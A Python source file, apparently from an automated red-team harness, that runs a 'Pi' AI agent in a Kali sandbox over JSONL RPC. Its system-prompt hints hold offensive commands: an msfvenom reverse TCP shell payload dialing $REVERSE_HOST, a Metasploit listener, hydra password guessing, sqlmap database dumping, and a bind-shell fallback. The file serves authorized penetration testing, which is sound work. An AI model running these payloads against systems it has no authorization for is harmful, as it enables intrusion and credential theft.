"""Pi RPC agent runtime adapter.

Port of the Go ``pi`` package (``session.go`` and ``toolchain.go``): the
hardened process command line, the strict-LF JSONL transport, event
normalization and the ``AgentSession`` implementation the kernel consumes.

The kernel never imports this module. Composition roots wire it in by calling
:func:`register` (the other adapters are registered the same way), which adds
the ``"pi"`` runtime kind to :mod:`red_harness.config`. This module deliberately
does not import ``red_harness.adapters.docker``: the process starter is a
duck-typed :class:`Starter` supplied by the composition root.

Wire/trust rules preserved from Go
----------------------------------
* Framing is strict LF JSONL. A final line without ``\\n``, a partial line,
  invalid JSON/binary garbage, or a frame over the byte bound is reported as a
  protocol failure event (and recorded as a typed error on the session); it is
  never silently skipped.
* ``agent_settled`` is completion; ``agent_end`` is *not* completion.
* Commands are explicit argv (no shell), JSON-encoded one-per-line, and secret
  values never reach the logs.

Divergences from Go (threading/process handles)
-----------------------------------------------
* Go channels become ``queue.Queue``; EOF is a ``None`` sentinel instead of a
  closed channel (the kernel's turn loop already treats ``None`` as EOF).
* Reader/writer coordination uses ``threading`` locks/events. ``write`` is a
  blocking call on the caller's thread instead of a goroutine selected against
  the context; an already-exited process surfaces as ``RPCClosedError``.
* Methods accept an optional ``timeout`` (seconds) because Python has no
  ``context.Context`` parameter on the port's methods. ``None`` waits until the
  process exits.
"""

from __future__ import annotations

import ipaddress
import json
import os
import queue
import socket
import stat
import threading
import time
from dataclasses import dataclass, field
from typing import Any, Callable, Optional, Protocol, runtime_checkable

from ..core import AgentDescriptor, HarnessError, Mount, ResourceSpec, Usage
from ..core.agent import (
    AgentEvent,
    AgentEventKind,
    ExitStatus,
    Process,
    ProcessSpec,
)

__all__ = [
    "Config",
    "DEFAULT_IMAGE",
    "Factory",
    "LogEvent",
    "MAX_RPC_FRAME_BYTES",
    "RPCClosedError",
    "RPCCommandError",
    "RPCError",
    "RPCFrameTooLargeError",
    "RPCProtocolError",
    "RPCTimeoutError",
    "ReverseShell",
    "Session",
    "Starter",
    "add_usage",
    "build_command",
    "compose_system_prompt",
    "derived_host_port",
    "discover_skills",
    "merge_config",
    "new_factory",
    "normalize_event",
    "parse_tool_start",
    "parse_turn_message",
    "read_bounded_line",
    "register",
    "reverse_shell_env",
]

#: Pinned image the SDK ships for Pi in Kali.
DEFAULT_IMAGE = "ghcr.io/red-copilot/harness-pi-kali:0.1.0"

#: Maximum bytes in one RPC frame (Go ``maxRPCFrameBytes``).
MAX_RPC_FRAME_BYTES = 4 << 20

DEFAULT_REVERSE_PORT = 4444


# --- typed protocol errors ----------------------------------------------------


class RPCError(HarnessError):
    """Base class for Pi RPC failures (typed, fail-closed)."""


class RPCProtocolError(RPCError):
    """Malformed framing, invalid configuration or an unexpected record."""


class RPCFrameTooLargeError(RPCProtocolError):
    """A single RPC frame exceeded the configured byte bound."""

    def __init__(self, limit: int) -> None:
        self.limit = limit
        super().__init__(f"rpc frame exceeds {limit} bytes")


class RPCCommandError(RPCError):
    """Pi answered a command with ``success: false``."""

    def __init__(self, message: str) -> None:
        self.message = message
        super().__init__(message)


class RPCTimeoutError(RPCError):
    """A command did not answer before the caller's timeout."""


class RPCClosedError(RPCError):
    """The session/process closed before the operation could complete."""


# --- configuration ------------------------------------------------------------


@dataclass
class ReverseShell:
    """Controlled callback channel (Go ``ReverseShell``)."""

    host: str = ""
    ports: list[int] = field(default_factory=list)
    host_ports: list[int] = field(default_factory=list)

    @classmethod
    def from_dict(cls, data: Any) -> "ReverseShell":
        if not isinstance(data, dict):
            return cls()
        return cls(
            host=str(data.get("host") or ""),
            ports=[int(port) for port in (data.get("ports") or [])],
            host_ports=[int(port) for port in (data.get("host_ports") or [])],
        )


@dataclass
class Config:
    """Immutable Pi adapter configuration (Go ``Config``).

    A request's ``AgentDescriptor.runtime`` dict may override these fields with
    the same shape.
    """

    provider: str = ""
    model: str = ""
    thinking: str = ""
    system_prompt: str = ""
    models_json: str = ""
    tools: list[str] = field(default_factory=list)
    extra_args: list[str] = field(default_factory=list)
    skills: list[str] = field(default_factory=list)
    image: str = ""
    # CLIs the image actually ships; rendered into the system prompt.
    toolchain: list[str] = field(default_factory=list)
    # One inbound path into the sandbox for reverse-shell handlers.
    reverse_shell: Optional[ReverseShell] = None

    @classmethod
    def from_dict(cls, data: Any) -> "Config":
        """Decode a runtime-config mapping, ignoring unknown fields (Go JSON)."""
        if not isinstance(data, dict):
            return cls()
        shell = data.get("reverse_shell")
        return cls(
            provider=str(data.get("provider") or ""),
            model=str(data.get("model") or ""),
            thinking=str(data.get("thinking") or ""),
            system_prompt=str(data.get("system_prompt") or ""),
            models_json=str(data.get("models_json") or ""),
            tools=[str(item) for item in (data.get("tools") or [])],
            extra_args=[str(item) for item in (data.get("extra_args") or [])],
            skills=[str(item) for item in (data.get("skills") or [])],
            image=str(data.get("image") or ""),
            toolchain=[str(item) for item in (data.get("toolchain") or [])],
            reverse_shell=ReverseShell.from_dict(shell) if shell is not None else None,
        )


def merge_config(base: Config, override: Config) -> Config:
    """Overlay non-empty override fields onto ``base`` (Go ``mergeConfig``)."""
    merged = Config(
        provider=base.provider,
        model=base.model,
        thinking=base.thinking,
        system_prompt=base.system_prompt,
        models_json=base.models_json,
        tools=list(base.tools),
        extra_args=list(base.extra_args),
        skills=list(base.skills),
        image=base.image,
        toolchain=list(base.toolchain),
        reverse_shell=base.reverse_shell,
    )
    if override.provider:
        merged.provider = override.provider
    if override.model:
        merged.model = override.model
    if override.thinking:
        merged.thinking = override.thinking
    if override.system_prompt:
        merged.system_prompt = override.system_prompt
    if override.models_json:
        merged.models_json = override.models_json
    if override.tools:
        merged.tools = list(override.tools)
    if override.extra_args:
        merged.extra_args = list(override.extra_args)
    if override.skills:
        merged.skills = list(override.skills)
    if override.image:
        merged.image = override.image
    if override.toolchain:
        merged.toolchain = list(override.toolchain)
    if override.reverse_shell is not None:
        merged.reverse_shell = override.reverse_shell
    return merged


# --- hardened command construction -------------------------------------------


@runtime_checkable
class Starter(Protocol):
    """Starts one agent process (Go ``Starter``)."""

    def start(self, spec: ProcessSpec) -> Process:
        ...


def _identifier(value: str, fallback: str) -> str:
    """Mirror ``internal/naming.Identifier`` without importing another adapter."""
    out: list[str] = []
    for char in value:
        if (
            ("a" <= char <= "z")
            or ("A" <= char <= "Z")
            or ("0" <= char <= "9")
            or char in "-_"
        ):
            out.append(char)
        else:
            out.append("_")
    return "".join(out) if out else fallback


def _tools_for_role(role: str) -> list[str]:
    if role == "reasoner":
        # The Reasoner cannot explore or run shell commands, but it must write
        # the protocol report consumed by the engine.
        return ["read", "write"]
    return ["read", "bash", "edit", "write"]


def build_command(
    agent: AgentDescriptor,
    role: str,
    config: Config,
    *skills: str,
) -> list[str]:
    """Return the fixed, hardened Pi RPC command line (Go ``BuildCommand``)."""
    del agent  # retained for parity with the Go signature
    args = [
        "pi",
        "--mode",
        "rpc",
        "--no-session",
        "--no-approve",
        "--no-context-files",
        "--no-extensions",
        "--no-mcp",
        "--no-prompt-templates",
        "--no-themes",
        "--no-skills",
    ]
    for skill in skills:
        args.extend(["--skill", skill])
    for skill in config.skills:
        args.extend(["--skill", skill])
    tools = list(config.tools) if config.tools else _tools_for_role(role)
    args.extend(["--tools", ",".join(tools), "--offline"])
    if config.provider:
        args.extend(["--provider", config.provider])
    if config.model:
        args.extend(["--model", config.model])
    if config.thinking:
        args.extend(["--thinking", config.thinking])
    prompt = compose_system_prompt(config)
    if prompt:
        args.extend(["--append-system-prompt", prompt])
    args.extend(config.extra_args)
    return args


# --- system prompt / toolchain ------------------------------------------------

_TOOL_HINTS: dict[str, str] = {
    "nuclei": "template-driven vulnerability scan; the set lives in "
    "$NUCLEI_TEMPLATES (/opt/nuclei-templates). `nuclei -u URL -t "
    "/opt/nuclei-templates/http -severity medium,high,critical -silent`. A "
    "template id is also the citation for the finding.",
    "searchsploit": "offline ExploitDB. `searchsploit <product> <version>`; "
    "`searchsploit -m <EDB-ID>` copies the exploit into the workspace; "
    "`searchsploit --cve CVE-2021-41773` maps a CVE to exploits.",
    "msfconsole": "`msfconsole -q -x 'use multi/handler; set PAYLOAD ...; set "
    "LHOST $REVERSE_HOST; set LPORT $REVERSE_PORT; run'` for a listener, or a "
    "module plus `set RHOSTS` for exploitation.",
    "msfvenom": "`msfvenom -p linux/x64/shell_reverse_tcp LHOST=$REVERSE_HOST "
    "LPORT=$REVERSE_PORT -f elf -o /workspace/payload` builds the payload for "
    "the published channel.",
    "nmap": "`nmap -sV -Pn -p- --min-rate 2000 HOST` for service and version "
    "discovery.",
    "sqlmap": "`sqlmap -u URL --batch --level 3 --risk 2 --dbs`; start with the "
    "injection point you already proved.",
    "ffuf": "`ffuf -u URL/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc all "
    "-fs 0`.",
    "gobuster": "`gobuster dir -u URL -w /usr/share/wordlists/dirb/common.txt "
    "-q`.",
    "hydra": "`hydra -l user -P /usr/share/wordlists/rockyou.txt HOST "
    "http-post-form ...` for credential guessing.",
    "playwright": "headless browser for pages that need JavaScript: `playwright "
    "screenshot --browser chromium URL out.png`.",
    "curl": "the default for HTTP probing; prefer it over writing a client.",
}

_KNOWLEDGE_TOOLS = ("nuclei", "searchsploit", "msfconsole", "msfvenom")


def _has_knowledge_tool(toolchain: list[str]) -> bool:
    return any(tool.strip() in _KNOWLEDGE_TOOLS for tool in toolchain)


def _join_ints(values: list[int]) -> str:
    return ",".join(str(value) for value in values)


def compose_system_prompt(config: Config) -> str:
    """Append the facts an agent cannot discover cheaply (Go ``composeSystemPrompt``)."""
    out: list[str] = []
    prompt = config.system_prompt.strip()
    if prompt:
        out.append(prompt)
    if config.toolchain:
        if out:
            out.append("")
        if _has_knowledge_tool(config.toolchain):
            out.append(
                "Knowledge rule: once you have a product name and a version, look it up "
                "before writing an exploit yourself. A hit gives you a reusable module and a "
                "citable id (EDB, CVE or template); a hand-rolled payload gives you neither."
            )
        out.append("Tooling installed in this image (verified, not optional):")
        for tool in config.toolchain:
            name = tool.strip()
            if not name:
                continue
            hint = _TOOL_HINTS.get(name)
            out.append(f"- {name}: {hint}" if hint else f"- {name}")
        out.append(
            "Reach for these before writing your own scanner: a tool result is evidence, "
            "a hand-rolled probe usually is not. Quote the exact command and its output when you "
            "report a finding."
        )
    if config.reverse_shell is not None:
        if out:
            out.append("")
        ports = _join_ints(config.reverse_shell.ports) or str(DEFAULT_REVERSE_PORT)
        out.append(
            "Controlled channel: the sandbox publishes a port the target can reach. "
            "The payload must dial $REVERSE_HOST:$REVERSE_PORT (published host port: "
            f"{ports}"
            "); the listener inside the sandbox binds $REVERSE_LISTEN_PORT. "
            "Read them from the environment, never guess, never use localhost. "
            "If a reverse connection does not arrive, test reachability first "
            "(curl/nc from the target side is not available, so check the listener with "
            "`ss -ltnp`) and fall back to a bind shell or a file-based channel rather than "
            "retrying the same payload."
        )
    return "\n".join(out)


# --- reverse shell ------------------------------------------------------------


def _split_host_port(address: str) -> tuple[str, int]:
    text = address.strip()
    if not text:
        return "", 9
    if text.startswith("["):
        end = text.find("]")
        if end != -1:
            host = text[1:end]
            rest = text[end + 1 :]
            port = rest[1:] if rest.startswith(":") else ""
            return host, int(port) if port.isdigit() else 9
    if text.count(":") == 1:
        host, port = text.rsplit(":", 1)
        return host, int(port) if port.isdigit() else 9
    return text, 9


def _local_address_for(addresses: list[str]) -> str:
    """Routing lookup, never loopback (Go ``localAddressFor``)."""
    for address in addresses:
        host, port = _split_host_port(address)
        if not host:
            continue
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
                sock.settimeout(0.3)
                sock.connect((host, port))
                local = sock.getsockname()[0]
        except (OSError, ValueError, OverflowError):
            continue
        try:
            parsed = ipaddress.ip_address(local)
        except ValueError:
            continue
        if not parsed.is_loopback and not parsed.is_unspecified:
            return local
    return ""


def derived_host_port(session_id: str, index: int) -> int:
    """Stable 41000-48999(x) host port derived from the session id (FNV-1a)."""
    value = 2166136261
    for byte in session_id.encode("utf-8"):
        value ^= byte
        value = (value * 16777619) & 0xFFFFFFFF
    return 41000 + (value % 8000) + index


def reverse_shell_env(
    shell: Optional[ReverseShell],
    addresses: list[str],
    session_id: str,
) -> tuple[dict[str, str], list[str]]:
    """Return (env, publish) for the controlled channel (Go ``ReverseShellEnv``)."""
    if shell is None:
        return {}, []
    container_ports = list(shell.ports) or [DEFAULT_REVERSE_PORT]
    host_ports = list(shell.host_ports) or [
        derived_host_port(session_id, index) for index in range(len(container_ports))
    ]
    if len(host_ports) != len(container_ports):
        raise RPCProtocolError(
            f"reverse_shell: {len(host_ports)} host ports for "
            f"{len(container_ports)} container ports"
        )
    host = shell.host or _local_address_for(addresses)
    if not host:
        raise RPCProtocolError(
            "reverse_shell: cannot derive an address the target can reach"
        )
    publish: list[str] = []
    for index, container_port in enumerate(container_ports):
        if not 1 <= container_port <= 65535:
            raise RPCProtocolError(
                f"reverse_shell: port {container_port} is out of range"
            )
        host_port = host_ports[index]
        if not 1 <= host_port <= 65535:
            raise RPCProtocolError(
                f"reverse_shell: host port {host_port} is out of range"
            )
        publish.append(f"{host_port}:{container_port}")
    env = {
        "REVERSE_HOST": host,
        # The payload dials these; the listener binds REVERSE_LISTEN_PORT.
        "REVERSE_PORT": str(host_ports[0]),
        "REVERSE_PORTS": _join_ints(host_ports),
        "REVERSE_LISTEN_PORT": str(container_ports[0]),
    }
    return env, publish


# --- skills -------------------------------------------------------------------


def discover_skills(root: str) -> list[str]:
    """Return ``/skills/<name>`` for each child directory holding ``SKILL.md``."""
    if not root:
        return []
    try:
        entries = sorted(os.scandir(root), key=lambda entry: entry.name)
    except FileNotFoundError:
        return []
    except OSError as err:
        raise RPCProtocolError(f"discover skills: {err}") from err
    skills: list[str] = []
    for entry in entries:
        if not entry.is_dir():
            continue
        skill_path = os.path.join(root, entry.name, "SKILL.md")
        try:
            os.stat(skill_path)
        except FileNotFoundError:
            continue
        except OSError as err:
            raise RPCProtocolError(f"discover skills: {err}") from err
        if not os.path.isdir(skill_path):
            skills.append("/skills/" + entry.name)
    return skills


# --- event normalization ------------------------------------------------------


@dataclass
class LogEvent:
    """One line of process stderr (Go ``core.LogEvent``)."""

    stream: str
    text: str


@dataclass
class ResponseRecord:
    """One Pi RPC response (Go ``responseRecord``)."""

    id: str = ""
    type: str = ""
    command: str = ""
    success: bool = False
    error: str = ""
    data: Any = None


def _decode_line(line: bytes | str) -> str:
    if isinstance(line, str):
        return line
    return bytes(line).decode("utf-8", "replace")


def normalize_event(record_type: str, line: bytes | str) -> AgentEvent:
    """Translate one Pi record into the runtime-neutral signal (Go ``normalizeEvent``).

    The native type and payload are kept verbatim for the audit trail.
    """
    raw = line if isinstance(line, (bytes, bytearray)) else str(line).encode("utf-8")
    event = AgentEvent(type=record_type, data=bytes(raw))
    if record_type in ("turn_end", "message_end"):
        event.kind = AgentEventKind.MESSAGE
        event.text, event.tools = parse_turn_message(raw)
    elif record_type == "tool_execution_start":
        event.kind = AgentEventKind.TOOL_START
        event.tool, event.tool_path, event.writes_file = parse_tool_start(raw)
    elif record_type == "tool_execution_end":
        event.kind = AgentEventKind.TOOL_END
    elif record_type == "agent_settled":
        event.kind = AgentEventKind.SETTLED
    elif record_type == "agent_end":
        event.kind = AgentEventKind.END
    return event


def parse_turn_message(line: bytes | str) -> tuple[str, list[str]]:
    try:
        payload = json.loads(_decode_line(line))
    except (ValueError, TypeError):
        return "", []
    if not isinstance(payload, dict):
        return "", []
    message = payload.get("message")
    content = message.get("content") if isinstance(message, dict) else None
    text_parts: list[str] = []
    tools: list[str] = []
    if isinstance(content, list):
        for part in content:
            if not isinstance(part, dict):
                continue
            kind = part.get("type")
            if kind == "text":
                value = part.get("text")
                if isinstance(value, str) and value.strip():
                    text_parts.append(value)
            elif kind == "toolCall":
                name = part.get("name")
                if isinstance(name, str) and name:
                    tools.append(name)
    if not tools:
        results = payload.get("toolResults")
        if isinstance(results, list):
            for tool in results:
                if isinstance(tool, dict):
                    name = tool.get("toolName")
                    if isinstance(name, str) and name:
                        tools.append(name)
    return "\n".join(text_parts), tools


def parse_tool_start(line: bytes | str) -> tuple[str, str, bool]:
    """Extract tool name, target path and the Pi write-tool flag."""
    try:
        payload = json.loads(_decode_line(line))
    except (ValueError, TypeError):
        return "", "", False
    if not isinstance(payload, dict):
        return "", "", False
    name = payload.get("toolName")
    name = name if isinstance(name, str) else ""
    args = payload.get("args")
    path = ""
    if isinstance(args, dict) and isinstance(args.get("path"), str):
        path = args["path"]
    return name, path, name == "write"


def _as_int(value: Any) -> int:
    if isinstance(value, bool):
        return 0
    if isinstance(value, int):
        return value
    if isinstance(value, float):
        return int(value)
    return 0


def _as_float(value: Any) -> float:
    if isinstance(value, bool):
        return 0.0
    if isinstance(value, (int, float)):
        return float(value)
    return 0.0


def add_usage(usage: Usage, raw: Any) -> None:
    """Accumulate one Pi usage object into ``usage`` in place (Go ``addUsage``)."""
    if isinstance(raw, (str, bytes, bytearray)):
        try:
            raw = json.loads(_decode_line(raw))
        except (ValueError, TypeError):
            return
    if not isinstance(raw, dict):
        return
    usage.input_tokens += _as_int(raw.get("input"))
    usage.output_tokens += _as_int(raw.get("output"))
    usage.total_tokens += _as_int(raw.get("totalTokens"))
    if usage.total_tokens == 0:
        usage.total_tokens += _as_int(raw.get("total_tokens"))
    cost = raw.get("cost")
    if isinstance(cost, dict):
        usage.cost_usd += _as_float(cost.get("total"))


# --- bounded framing ----------------------------------------------------------


def _drain_line(reader: Any) -> None:
    """Consume the remainder of an oversized frame so the stream stays aligned."""
    while True:
        try:
            rest = reader.readline(8192)
        except (OSError, ValueError):
            return
        if not rest or rest.endswith(b"\n") or rest.endswith("\n"):
            return


def read_bounded_line(reader: Any, max_bytes: int) -> tuple[bytes, bool]:
    """Read one LF-terminated line bounded by ``max_bytes``.

    Returns ``(line, eof)``. Raises :class:`RPCFrameTooLargeError` when the line
    exceeds the bound (after draining to the next newline).
    """
    chunks: list[bytes] = []
    total = 0
    while True:
        limit = -1 if max_bytes <= 0 else max_bytes - total
        if max_bytes > 0 and limit <= 0:
            _drain_line(reader)
            raise RPCFrameTooLargeError(max_bytes)
        chunk = reader.readline(limit)
        if not chunk:
            return b"".join(chunks), True
        if isinstance(chunk, str):
            chunk = chunk.encode("utf-8")
        chunks.append(chunk)
        total += len(chunk)
        if chunk.endswith(b"\n"):
            return b"".join(chunks), False
        if max_bytes > 0 and total >= max_bytes:
            # A complete line of exactly max bytes is fine only if EOF follows.
            probe = reader.readline(1)
            if isinstance(probe, str):
                probe = probe.encode("utf-8")
            if probe:
                chunks.append(probe)
                _drain_line(reader)
                raise RPCFrameTooLargeError(max_bytes)
            return b"".join(chunks), True


# --- factory ------------------------------------------------------------------


class Factory:
    """Create Pi RPC sessions from runtime-neutral requests (Go ``Factory``)."""

    def __init__(self, config: Optional[Config] = None, starter: Optional[Starter] = None) -> None:
        self.config = config or Config()
        self.starter = starter

    def with_starter(self, starter: Starter) -> "Factory":
        return Factory(self.config, starter)

    def new_session(self, request: Any) -> "Session":
        if self.starter is None:
            raise RPCProtocolError("pi session requires a process starter")
        config = self.config
        override = _config_from_runtime(_runtime_override_config(getattr(request, "agent", None)))
        if override is not None:
            config = merge_config(config, override)

        workspace_dir = getattr(request, "workspace_dir", "") or ""
        if config.models_json:
            _write_models_json(
                config.models_json, workspace_dir, getattr(request, "redactor", None)
            )

        skills = discover_skills(getattr(request, "skills_dir", "") or "")
        agent = request.agent
        role = getattr(request, "role", "")
        command = build_command(agent, role, config, *skills)
        image = getattr(agent, "image", "") or config.image or DEFAULT_IMAGE

        target = getattr(request, "target", None)
        target_runtime = getattr(target, "runtime", None)
        network = getattr(agent, "network", "") or "bridge"
        if target_runtime is not None and getattr(target_runtime, "network", ""):
            network = target_runtime.network

        caps = list(getattr(agent, "cap_add", []) or [])
        if not caps and role == "executor":
            caps = ["NET_RAW"]

        env: dict[str, str] = dict(getattr(request, "env", None) or {})
        env["PI_CODING_AGENT_DIR"] = "/workspace/.pi"
        env["HOME"] = "/workspace"
        if target_runtime is not None and getattr(target_runtime, "egress_proxy", ""):
            proxy = target_runtime.egress_proxy
            env["HTTP_PROXY"] = env["HTTPS_PROXY"] = proxy
            env["http_proxy"] = env["https_proxy"] = proxy
            env["NO_PROXY"] = env["no_proxy"] = "localhost,127.0.0.1,::1"

        shell_env, publish = reverse_shell_env(
            config.reverse_shell,
            list(getattr(target, "addresses", []) or []),
            getattr(request, "session_id", "") or "",
        )
        env.update(shell_env)

        mounts = [
            Mount(getattr(request, "task_dir", "") or "", "/task", True),
            Mount(getattr(request, "skills_dir", "") or "", "/skills", True),
            Mount(workspace_dir, "/workspace", False),
        ]
        mounts.extend(getattr(agent, "mounts", []) or [])

        resources = getattr(agent, "resources", None) or ResourceSpec()
        pids_limit = getattr(resources, "pids_limit", 0) or 256
        memory = getattr(resources, "memory", "") or "2g"
        cpus = getattr(resources, "cpus", "") or "2"

        session_id = getattr(request, "session_id", "") or ""
        run_id = getattr(request, "run_id", "") or ""
        spec = ProcessSpec(
            image=image,
            command=command,
            env=env,
            mounts=mounts,
            network=network,
            cap_add=caps,
            name="harness_pi_" + _identifier(f"{run_id}_{session_id}", "session"),
            labels={"harness.run_id": run_id, "harness.session_id": session_id},
            working_dir="/workspace",
            user=f"{_uid()}:{_gid()}",
            read_only_root=True,
            pids_limit=pids_limit,
            memory=memory,
            cpus=cpus,
            publish=publish,
        )
        try:
            proc = self.starter.start(spec)
        except RPCError:
            raise
        except Exception as err:  # noqa: BLE001 - adapter boundary
            raise RPCProtocolError(f"start pi process: {err}") from err
        return Session(proc)


def _uid() -> int:
    getuid = getattr(os, "getuid", None)
    return getuid() if callable(getuid) else 0


def _gid() -> int:
    getgid = getattr(os, "getgid", None)
    return getgid() if callable(getgid) else 0


def _runtime_override_config(agent: Any) -> Any:
    """The per-session runtime config, whichever attribute carries it.

    ``AgentDescriptor.runtime`` is the raw runtime config (dict or JSON
    string). The kernel's ``AgentSpec`` instead holds the config as
    ``runtime_config`` while ``runtime`` carries the adapter factory object,
    which is never a config. Passing a spec through unchanged therefore must
    not misread the factory as configuration.
    """
    if agent is None:
        return None
    config = getattr(agent, "runtime_config", None)
    if config is not None:
        return config
    runtime = getattr(agent, "runtime", None)
    if isinstance(runtime, (str, bytes, bytearray, dict)):
        return runtime
    return None


def _config_from_runtime(runtime: Any) -> Optional[Config]:
    if runtime is None:
        return None
    if isinstance(runtime, (bytes, bytearray)):
        runtime = bytes(runtime).decode("utf-8", "replace")
    if isinstance(runtime, str):
        text = runtime.strip()
        if not text:
            return None
        try:
            runtime = json.loads(text)
        except ValueError as err:
            raise RPCProtocolError(f"invalid pi runtime config: {err}") from err
    if not isinstance(runtime, dict):
        raise RPCProtocolError("invalid pi runtime config")
    if not runtime:
        return None
    return Config.from_dict(runtime)


def _write_models_json(models_json: str, workspace_dir: str, redactor: Any) -> None:
    try:
        json.loads(models_json)
    except ValueError as err:
        raise RPCProtocolError("pi models_json is not valid JSON") from err
    pi_dir = os.path.join(workspace_dir, ".pi")
    try:
        os.makedirs(pi_dir, mode=0o700, exist_ok=True)
    except OSError as err:
        raise RPCProtocolError(f"create pi config directory: {err}") from err
    # The workspace is agent-writable, so `.pi` can be a symlink pointing at a
    # host directory. Writing through it would let the agent choose the host
    # file we overwrite.
    if os.path.islink(pi_dir) or not _is_plain_directory(pi_dir):
        raise RPCProtocolError("pi config directory is not a real directory")
    payload = models_json
    if redactor is not None:
        redacted = redactor.redact_json(models_json)
        payload = redacted.decode("utf-8") if isinstance(redacted, (bytes, bytearray)) else str(redacted)
    try:
        json.loads(payload)
    except ValueError as err:
        raise RPCProtocolError("pi models_json became invalid after redaction") from err
    path = os.path.join(pi_dir, "models.json")
    if os.path.islink(path):
        raise RPCProtocolError("pi models.json must not be a symlink")
    try:
        # O_NOFOLLOW makes the symlink check atomic with the open, so a link
        # swapped in after the check cannot redirect the write either.
        descriptor = os.open(
            path,
            os.O_WRONLY | os.O_CREAT | os.O_TRUNC | getattr(os, "O_NOFOLLOW", 0),
            0o600,
        )
        with os.fdopen(descriptor, "w", encoding="utf-8") as handle:
            handle.write(payload)
        os.chmod(path, 0o600)
    except OSError as err:
        raise RPCProtocolError(f"write pi models.json: {err}") from err


def _is_plain_directory(path: str) -> bool:
    try:
        return stat.S_ISDIR(os.lstat(path).st_mode)
    except OSError:
        return False


def new_factory(config: Optional[Config] = None) -> Factory:
    return Factory(config or Config())


# --- session ------------------------------------------------------------------


class Session:
    """One Pi RPC process implementing ``engine.ports.AgentSession``.

    ``events()`` and ``logs()`` return ``queue.Queue`` objects; a ``None``
    sentinel is enqueued when the process exits or the session closes so
    consumers observe EOF.
    """

    def __init__(
        self,
        proc: Process,
        *,
        max_frame_bytes: int = MAX_RPC_FRAME_BYTES,
        close_timeout: float = 2.0,
        read_join_timeout: float = 2.0,
    ) -> None:
        self.proc = proc
        self.max_frame_bytes = max_frame_bytes
        self.close_timeout = close_timeout
        self.read_join_timeout = read_join_timeout

        self._stdin = proc.stdin()
        self._stdout = proc.stdout()
        self._stderr = proc.stderr()

        self._events: queue.Queue[Any] = queue.Queue(maxsize=256)
        self._logs: queue.Queue[Any] = queue.Queue(maxsize=256)

        self._pending_lock = threading.Lock()
        self._pending: dict[str, queue.Queue[ResponseRecord]] = {}
        self._next_id = 0
        self._id_lock = threading.Lock()

        self._write_lock = threading.Lock()
        self._stdin_lock = threading.Lock()
        self._stdin_closed = False

        self._streams_lock = threading.Lock()
        self._streams_closed = threading.Event()
        self._streams_finished = False

        self._usage_lock = threading.Lock()
        self._usage = Usage()

        self._exited = threading.Event()
        self._closing = threading.Event()
        self._closed = threading.Event()

        self._close_lock = threading.Lock()
        self._close_started = False

        self._abort_lock = threading.Lock()
        self._aborted = False

        self._error_lock = threading.Lock()
        self.protocol_error: Optional[RPCError] = None

        self._readers = [
            threading.Thread(target=self._read_stdout, name="pi-stdout", daemon=True),
            threading.Thread(target=self._read_stderr, name="pi-stderr", daemon=True),
        ]
        for thread in self._readers:
            thread.start()
        self._waiter = threading.Thread(target=self._wait_process, name="pi-wait", daemon=True)
        self._waiter.start()

    # -- AgentSession surface --------------------------------------------------

    def events(self) -> queue.Queue[Any]:
        return self._events

    def logs(self) -> queue.Queue[Any]:
        return self._logs

    def usage(self) -> Usage:
        with self._usage_lock:
            return Usage(
                input_tokens=self._usage.input_tokens,
                output_tokens=self._usage.output_tokens,
                total_tokens=self._usage.total_tokens,
                model_calls=self._usage.model_calls,
                tool_calls=self._usage.tool_calls,
                cost_usd=self._usage.cost_usd,
            )

    def prompt(self, prompt: str, timeout: Optional[float] = None) -> None:
        # A new turn must be abortable. The flag stays set for the turn that
        # was just aborted so a duplicate abort is one command, not forever.
        with self._abort_lock:
            self._aborted = False
        self._send_and_wait({"type": "prompt", "message": prompt}, timeout)

    def reset(self, timeout: Optional[float] = None) -> None:
        with self._abort_lock:
            self._aborted = False
        self._send_and_wait({"type": "new_session"}, timeout)

    def abort(self, timeout: Optional[float] = None) -> None:
        """Abort the current turn. Concurrent-safe and idempotent."""
        with self._abort_lock:
            if self._aborted:
                return
            self._aborted = True
        self._send_and_wait({"type": "abort"}, timeout)

    def close(self) -> None:
        """Close stdin, then wait/kill, drain readers and enqueue EOF. Idempotent."""
        with self._close_lock:
            if self._close_started:
                return
            self._close_started = True
        self._closing.set()
        errors: list[BaseException] = []
        self._close_stdin()
        exited = self._exited.wait(self.close_timeout)
        if not exited:
            try:
                self.proc.kill()
            except Exception as err:  # noqa: BLE001 - adapter boundary
                errors.append(err)
            exited = self._exited.wait(self.close_timeout)
            if not exited:
                errors.append(RPCClosedError("pi process did not exit after kill"))
        for thread in self._readers:
            thread.join(self.read_join_timeout)
        self._finish_streams()
        self._closed.set()
        if errors:
            err = RPCClosedError(f"close pi session: {errors[0]}")
            raise err from errors[0]

    # -- command transport -----------------------------------------------------

    def _send_and_wait(
        self, command: dict[str, Any], timeout: Optional[float] = None
    ) -> ResponseRecord:
        if self._closed.is_set() or self._closing.is_set():
            raise RPCClosedError("pi session is closed")
        with self._id_lock:
            self._next_id += 1
            ident = f"harness-{self._next_id}"
        payload = dict(command)
        payload["id"] = ident
        response: queue.Queue[ResponseRecord] = queue.Queue(maxsize=1)
        with self._pending_lock:
            self._pending[ident] = response
        try:
            try:
                data = json.dumps(
                    payload, separators=(",", ":"), ensure_ascii=False
                ).encode("utf-8")
            except (TypeError, ValueError) as err:
                raise RPCProtocolError(f"encode rpc command: {err}") from err
            self._write_command(data + b"\n")
            deadline = None if timeout is None else time.monotonic() + timeout
            while True:
                try:
                    record = response.get(timeout=0.05)
                    break
                except queue.Empty:
                    if self._exited.is_set():
                        raise RPCClosedError("pi exited before responding") from None
                    if self._closed.is_set():
                        raise RPCClosedError("pi session is closed") from None
                    if deadline is not None and time.monotonic() >= deadline:
                        raise RPCTimeoutError(
                            f"pi command {payload['type']!r} timed out"
                        ) from None
            if not record.success:
                raise RPCCommandError(record.error or "pi command failed")
            return record
        finally:
            with self._pending_lock:
                self._pending.pop(ident, None)

    def _write_command(self, data: bytes) -> None:
        with self._write_lock:
            if self._closed.is_set() or self._closing.is_set():
                raise RPCClosedError("pi session is closed")
            if self._exited.is_set():
                raise RPCClosedError("pi exited before writing command")
            if self._stdin_closed:
                raise RPCClosedError("pi stdin is closed")
            try:
                written = self._stdin.write(data)
                # The stream is block-buffered: without an explicit flush the
                # command can sit in Python's buffer forever and the agent
                # process waits for input that was never delivered.
                flush = getattr(self._stdin, "flush", None)
                if callable(flush):
                    flush()
            except (OSError, ValueError) as err:
                self._close_stdin()
                raise RPCClosedError(f"write rpc command: {err}") from err
            if written is not None and written != len(data):
                self._close_stdin()
                raise RPCClosedError("write rpc command: short write")

